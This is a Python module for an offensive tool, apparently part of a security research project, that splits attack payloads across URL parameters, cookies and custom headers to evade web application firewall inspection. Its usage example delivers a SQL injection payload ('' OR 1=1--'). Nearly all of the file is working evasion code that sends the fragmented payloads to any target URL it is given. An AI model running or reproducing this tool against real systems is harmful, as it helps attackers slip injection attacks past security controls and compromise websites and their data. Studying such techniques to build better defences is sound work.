"""
Request Fragmenter - Main Engine Module

Distributed payload delivery across multiple requests to evade WAF inspection.

Author: V-8 Security Research Team
"""

import asyncio
import logging
from typing import Optional, Dict, List
import httpx

from .config import FragmentationConfig, FragmentationResult, FragmentationStrategy
from .strategies import STRATEGY_MAP

logger = logging.getLogger(__name__)


class RequestFragmenter:
    """
    Professional request fragmentation engine.
    
    Distributes attack payloads across multiple requests/parameters
    to evade WAF detection. WAFs inspect individual requests, not
   cross-request patterns.
    
    Supported strategies:
    - Parameter Chaining: Split across multiple URL parameters
    - Cookie Smuggling: Hide in cookies
    - Session-Based: Store in server session across requests
    - Header Smuggling: Hide in custom headers
    
    Usage:
        fragmenter = RequestFragmenter(client)
        
        result = await fragmenter.deliver_fragmented(
            url="https://example.com",
            payload="' OR 1=1--",
            strategy=FragmentationStrategy.PARAMETER_CHAINING
        )
    """
    
    def __init__(
        self,
        client: httpx.AsyncClient,
        config: Optional[FragmentationConfig] = None
    ):
        """
        Initialize Request Fragmenter.
        
        Args:
            client: Async HTTP client
            config: Fragmentation configuration
        """
        self.client = client
        self.config = config or FragmentationConfig()
        self.config.validate()
    
    async def deliver_fragmented(
        self,
        url: str,
        payload: str,
        strategy: Optional[FragmentationStrategy] = None
    ) -> Dict:
        """
        Deliver fragmented payload to target.
        
        Args:
            url: Target URL
            payload: Attack payload to fragment
            strategy: Fragmentation strategy (uses config default if not provided)
            
        Returns:
            Final response dict
        """
        # Use strategy from config if not specified
        if strategy:
            self.config.strategy = strategy
        
        logger.info(
            f"[RequestFragmenter] Delivering payload via {self.config.strategy.value} strategy"
        )
        
        # Fragment payload
        fragmentation = self._fragment_payload(payload)
        
        logger.debug(
            f"[RequestFragmenter] Payload fragmented into {fragmentation.get_fragment_count()} parts"
        )
        
        # Deliver based on strategy
        if self.config.strategy == FragmentationStrategy.PARAMETER_CHAINING:
            return await self._deliver_parameter_chaining(url, fragmentation)
        
        elif self.config.strategy == FragmentationStrategy.COOKIE_BASED:
            return await self._deliver_cookie_based(url, fragmentation)
        
        elif self.config.strategy == FragmentationStrategy.HEADER_SMUGGLING:
            return await self._deliver_header_smuggling(url, fragmentation)
        
        else:
            raise ValueError(f"Unsupported strategy: {self.config.strategy}")
    
    def _fragment_payload(self, payload: str) -> FragmentationResult:
        """Fragment payload using configured strategy."""
        strategy_class = STRATEGY_MAP.get(self.config.strategy.value)
        if not strategy_class:
            raise ValueError(f"No implementation for strategy: {self.config.strategy}")
        
        strategy = strategy_class(self.config)
        return strategy.fragment(payload)
    
    async def _deliver_parameter_chaining(
        self,
        url: str,
        fragmentation: FragmentationResult
    ) -> Dict:
        """
        Deliver via parameter chaining (single request, multiple params).
        
        Example: ?p0=JyBP&p1=UiAx&p2==MS0t
        """
        # Build params dict
        params = {}
        param_names = fragmentation.metadata['param_names']
        
        for i, fragment in enumerate(fragmentation.fragments):
            params[param_names[i]] = fragment
        
        # Send single request
        try:
            response = await self.client.get(
                url,
                params=params,
                timeout=15.0
            )
            
            logger.info(
                f"[RequestFragmenter] Parameter chaining delivered → {response.status_code}"
            )
            
            return {
                'status': response.status_code,
                'content': response.text,
                'headers': dict(response.headers),
                'url': str(response.url)
            }
            
        except Exception as e:
            logger.error(f"[RequestFragmenter] Delivery failed: {e}")
            return {'status': 0, 'content': '', 'error': str(e)}
    
    async def _deliver_cookie_based(
        self,
        url: str,
        fragmentation: FragmentationResult
    ) -> Dict:
        """Deliver via cookies (single request, multiple cookies)."""
        # Build cookies dict
        cookies = {}
        cookie_names = fragmentation.metadata['cookie_names']
        
        for i, fragment in enumerate(fragmentation.fragments):
            cookies[cookie_names[i]] = fragment
        
        try:
            response = await self.client.get(
                url,
                cookies=cookies,
                timeout=15.0
            )
            
            logger.info(
                f"[RequestFragmenter] Cookie delivery sent → {response.status_code}"
            )
            
            return {
                'status': response.status_code,
                'content': response.text,
                'headers': dict(response.headers),
                'url': str(response.url)
            }
            
        except Exception as e:
            logger.error(f"[RequestFragmenter] Cookie delivery failed: {e}")
            return {'status': 0, 'content': '', 'error': str(e)}
    

    
    async def _deliver_header_smuggling(
        self,
        url: str,
        fragmentation: FragmentationResult
    ) -> Dict:
        """Deliver via custom headers."""
        # Build headers dict
        custom_headers = {}
        header_names = fragmentation.metadata['header_names']
        
        for i, fragment in enumerate(fragmentation.fragments):
            custom_headers[header_names[i]] = fragment
        
        try:
            response = await self.client.get(
                url,
                headers=custom_headers,
                timeout=15.0
            )
            
            logger.info(
                f"[RequestFragmenter] Header smuggling delivered → {response.status_code}"
            )
            
            return {
                'status': response.status_code,
                'content': response.text,
                'headers': dict(response.headers),
                'url': str(response.url)
            }
            
        except Exception as e:
            logger.error(f"[RequestFragmenter] Header delivery failed: {e}")
            return {'status': 0, 'content': '', 'error': str(e)}
